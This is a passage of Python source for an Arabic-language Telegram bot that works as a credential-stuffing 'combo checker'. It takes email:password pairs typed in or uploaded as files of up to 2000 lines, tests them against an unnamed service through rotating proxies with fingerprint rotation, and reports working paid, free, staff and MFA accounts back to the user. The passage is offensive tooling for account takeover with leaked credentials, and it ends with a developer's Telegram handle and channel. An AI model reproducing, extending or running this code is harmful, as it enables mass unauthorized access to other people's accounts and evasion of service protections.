            text=(f'<tg-emoji emoji-id="{E_SEARCH}">🔍</tg-emoji> <b>{F("فحص فردي")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> <b>{F("أرسل")}:</b>\n'f'<code>email:password</code>')
            edit_safe(chat_id,msg_id,text,cancel_kb())
        elif data=="file_check":
            user_states[uid]="waiting_file"
            text=(f'<tg-emoji emoji-id="{E_FOLDER}">📁</tg-emoji> <b>{F("فحص ملف")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("أرسل ملف .txt يحتوي الكومبو")}\n'f'{F("الصيغة")}: <code>email:password</code>')
            edit_safe(chat_id,msg_id,text,cancel_kb())
        elif data=="proxy_menu":
            text=(f'<tg-emoji emoji-id="{E_SHIELD}">🛡</tg-emoji> <b>{F("إعداد البروكسي")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("الحالي")}: <code>{len(_PROXY_POOL)}</code>')
            edit_safe(chat_id,msg_id,text,proxy_menu_kb())
        elif data=="proxy_upload":
            user_states[uid]="waiting_proxy"
            text=(f'<tg-emoji emoji-id="{E_LINK}">🔗</tg-emoji> <b>{F("رفع البروكسيات")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'{F("أرسل ملف .txt فيه بروكسي في كل سطر")}')
            edit_safe(chat_id,msg_id,text,cancel_kb())
        elif data=="proxy_clear":
            _PROXY_POOL.clear(); _PROXY_BAD.clear(); _PROXY_COOL.clear()
            text=(f'<tg-emoji emoji-id="{E_CHECK}">✅</tg-emoji> <b>{F("تم مسح البروكسيات")}</b>')
            edit_safe(chat_id,msg_id,text,proxy_menu_kb())
        elif data in ("stop_auto","stop_scan"):
            if AUTO_RUNNING.get(chat_id):
                AUTO_STOP[chat_id]=True
                _STOP.set()
                send_safe(chat_id,f'<tg-emoji emoji-id="{E_WARN}">⚠️</tg-emoji> <b>{F("جاري إيقاف الفحص")}</b>\n'f'{F("سيتم الإيقاف بعد الكومبو الحالي")}',main_kb())
            else:
                send_safe(chat_id,f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("لا يوجد فحص شغال حالياً")}',main_kb())
        elif data=="stats":
            with STATS_LOCK: s=dict(STATS)
            text=(f'<tg-emoji emoji-id="{E_STATS}">📊</tg-emoji> <b>{F("الإحصائيات")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n\n"f'<tg-emoji emoji-id="{E_EYE}">👁</tg-emoji> <b>{F("الإجمالي")}:</b> <code>{s["total"]}</code>\n'f'<tg-emoji emoji-id="{E_PREMIUM}">💎</tg-emoji> <b>{F("المدفوعة")}:</b> <code>{s["paid"]}</code>\n'f'<tg-emoji emoji-id="{E_CHECK}">🆓</tg-emoji> <b>{F("المجانية")}:</b> <code>{s["free"]}</code>\n'f'<tg-emoji emoji-id="{E_CROSS}">❌</tg-emoji> <b>{F("الخاطئة")}:</b> <code>{s["bad"]}</code>\n'f'<tg-emoji emoji-id="{E_WARN}">⚠️</tg-emoji> <b>{F("الأخطاء")}:</b> <code>{s["error"]}</code>\n'f'<tg-emoji emoji-id="{E_SHIELD}">🛡</tg-emoji> <b>{F("البروكسيات")}:</b> <code>{len(_PROXY_POOL)}</code>')
            edit_safe(chat_id,msg_id,text,stats_kb())
        elif data=="back_start":
            user_states[uid]=None
            welcome=(f'<tg-emoji emoji-id="{E_ROCKET}">🚀</tg-emoji> <b>{F("أهلاً")} {esc(call.from_user.first_name)}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("اختر من القائمة")}:')
            edit_safe(chat_id,msg_id,welcome,main_kb())
    except Exception as e: print(f"[!] cb: {e}")
@bot.message_handler(func=lambda m: True,content_types=['text'])
def msg_handler(message):
    uid=message.from_user.id
    chat_id=message.chat.id
    text=(message.text or "").strip()
    state=user_states.get(uid)
    if text.startswith("/"): return
    if state=="auto_count":
        user_states[uid]=None
        try:
            count=int(text)
            if count<1 or count>5000:
                send_safe(chat_id,f"❌ {F('أدخل رقم من 1 إلى 5000')}",main_kb()); return
        except:
            send_safe(chat_id,f"❌ {F('رقم غير صحيح')}",main_kb()); return
        if AUTO_RUNNING.get(chat_id):
            send_safe(chat_id,f"⚠️ {F('الفحص شغّال بالفعل')}",main_kb()); return
        threading.Thread(target=auto_check_worker,args=(chat_id,count),daemon=True).start()
        return
    if state=="waiting_combo":
        user_states[uid]=None
        if ":" not in text:
            send_safe(chat_id,f'❌ <b>{F("صيغة غير صحيحة")}</b>\n{F("أرسل")} <code>email:password</code>',main_kb()); return
        m=send_safe(chat_id,f'<tg-emoji emoji-id="{E_BOLT}">⚡</tg-emoji> <b>{F("جاري الفحص...")}</b>\n<code>{esc(text.split(":",1)[0])}</code>')
        _STOP.clear()
        AUTO_STOP[chat_id]=False
        try:
            r=check_with_retries(text)
            kind=get_kind(r)
            with STATS_LOCK:
                STATS["total"]+=1
                if kind in ("paid","paid_exhausted","staff"): STATS["paid"]+=1
                elif kind in STATS: STATS[kind]+=1
                else: STATS["error"]+=1
            try: bot.delete_message(chat_id,m.message_id)
            except: pass
            send_safe(chat_id,format_result(r),report_kb())
        except Exception as e:
            try: bot.delete_message(chat_id,m.message_id)
            except: pass
            send_safe(chat_id,f'❌ <b>{F("خطأ")}:</b> {esc(str(e)[:150])}',main_kb())
        return
    if state=="waiting_file":
        send_safe(chat_id,f"📁 {F('أرسل الملف كمستند (.txt)')}",main_kb()); return
    if state=="waiting_proxy":
        send_safe(chat_id,f"🛡 {F('أرسل البروكسيات كملف .txt')}",main_kb()); return
    send_safe(chat_id,f'<tg-emoji emoji-id="{E_INFO}">ℹ️</tg-emoji> {F("اختر من القائمة")}\n/start',main_kb())
@bot.message_handler(content_types=['document'])
def doc_handler(message):
    uid=message.from_user.id
    chat_id=message.chat.id
    state=user_states.get(uid)
    if state not in ("waiting_file","waiting_proxy"):
        send_safe(chat_id,f"ℹ️ {F('لا يوجد ملف مطلوب')}",main_kb()); return
    try:
        file_info=bot.get_file(message.document.file_id)
        content=bot.download_file(file_info.file_path).decode("utf-8",errors="ignore")
    except Exception as e:
        send_safe(chat_id,f"❌ {F('فشل التحميل')}: {esc(str(e)[:100])}",main_kb()); return
    if state=="waiting_proxy":
        user_states[uid]=None
        proxies=load_proxies(content)
        _PROXY_POOL.clear()
        _PROXY_POOL.extend(proxies)
        _PROXY_BAD.clear(); _PROXY_COOL.clear()
        send_safe(chat_id,f'<tg-emoji emoji-id="{E_CHECK}">✅</tg-emoji> <b>{F("تم تحميل البروكسيات")}</b>\n'f'{F("العدد")}: <code>{len(proxies)}</code>',main_kb())
        return
    user_states[uid]=None
    combos=[]
    for line in content.splitlines():
        line=line.strip()
        if not line or line.startswith("#"): continue
        if ":" in line: combos.append(line)
    if not combos:
        send_safe(chat_id,f"❌ {F('لا يوجد كومبو صحيح')}",main_kb()); return
    if AUTO_RUNNING.get(chat_id):
        send_safe(chat_id,f"⚠️ {F('يوجد فحص شغال بالفعل')}",main_kb()); return
    total=min(len(combos),2000)
    send_safe(chat_id,f'📁 <b>{F("تم تحميل الملف")}</b>: {len(combos)} {F("كومبو")}')
    def file_worker():
        AUTO_STOP[chat_id]=False
        AUTO_RUNNING[chat_id]=True
        _STOP.clear()
        done=0
        hits=0
        start_time=time.time()
        msg=send_safe(chat_id,f'<tg-emoji emoji-id="{E_FOLDER}">📁</tg-emoji> <b>{F("جاري فحص الملف")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_EYE}">👁</tg-emoji> <b>{F("التقدم")}:</b> 0/{total}\n'f'<tg-emoji emoji-id="{E_PREMIUM}">💎</tg-emoji> <b>{F("المدفوعة")}:</b> 0\n'f'<tg-emoji emoji-id="{E_STATS}">📊</tg-emoji> <b>{F("السرعة")}:</b> 0.00/s',stop_scan_kb())
        for combo in combos[:2000]:
            if AUTO_STOP.get(chat_id): break
            try:
                rl_wait()
                r=check_with_retries(combo)
                kind=get_kind(r)
                with STATS_LOCK:
                    STATS["total"]+=1
                    if kind in ("paid","paid_exhausted","staff"):
                        STATS["paid"]+=1; hits+=1
                    elif kind in STATS: STATS[kind]+=1
                    else: STATS["error"]+=1
                done+=1
                if kind in ("paid","staff","free","mfa"):
                    send_safe(chat_id,format_result(r),report_kb())
                    time.sleep(0.3)
                if done%10==0 and msg is not None:
                    elapsed=time.time()-start_time
                    speed=done/elapsed if elapsed>0 else 0
                    try:
                        bot.edit_message_text(f'<tg-emoji emoji-id="{E_FOLDER}">📁</tg-emoji> <b>{F("جاري فحص الملف")}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_EYE}">👁</tg-emoji> <b>{F("التقدم")}:</b> {done}/{total}\n'f'<tg-emoji emoji-id="{E_PREMIUM}">💎</tg-emoji> <b>{F("المدفوعة")}:</b> {hits}\n'f'<tg-emoji emoji-id="{E_STATS}">📊</tg-emoji> <b>{F("السرعة")}:</b> {speed:.2f}/s',chat_id,msg.message_id,reply_markup=stop_scan_kb(),parse_mode="HTML")
                    except: pass
            except: pass
        elapsed=time.time()-start_time
        AUTO_RUNNING[chat_id]=False
        stopped=bool(AUTO_STOP.get(chat_id))
        AUTO_STOP[chat_id]=False
        title="تم إيقاف فحص الملف" if stopped else "انتهى فحص الملف"
        send_safe(chat_id,f'<tg-emoji emoji-id="{E_CHECK}">✅</tg-emoji> <b>{F(title)}</b>\n'"━━━━━━━━━━━━━━━━━━━━\n"f'<tg-emoji emoji-id="{E_EYE}">👁</tg-emoji> <b>{F("تم فحص")}:</b> {done}/{total}\n'f'<tg-emoji emoji-id="{E_PREMIUM}">💎</tg-emoji> <b>{F("المدفوعة")}:</b> {hits}\n'f'<tg-emoji emoji-id="{E_TIME}">⏰</tg-emoji> <b>{F("الوقت")}:</b> {elapsed:.1f}s',main_kb())
    threading.Thread(target=file_worker,daemon=True).start()
def main():
    print("🚀 Starting bot...")
    print(f"🐍 curl_cffi: {'ON' if _HAVE_CFFI else 'OFF'}")
    print(f"🧬 FP rotation: {CFG['fp_rotate']}")
    try:
        bot.remove_webhook(); time.sleep(1)
    except: pass
    print("✅ Ready.\n")
    while True:
        try:
            bot.infinity_polling(timeout=30,long_polling_timeout=30,none_stop=True,skip_pending=True)
        except KeyboardInterrupt: break
        except Exception as e:
            print(f"⚠️ {e}"); time.sleep(5)
if __name__ == "__main__":
    main()
# Dev: @S_V_S_1
# Channel: https://t.me/anankfg
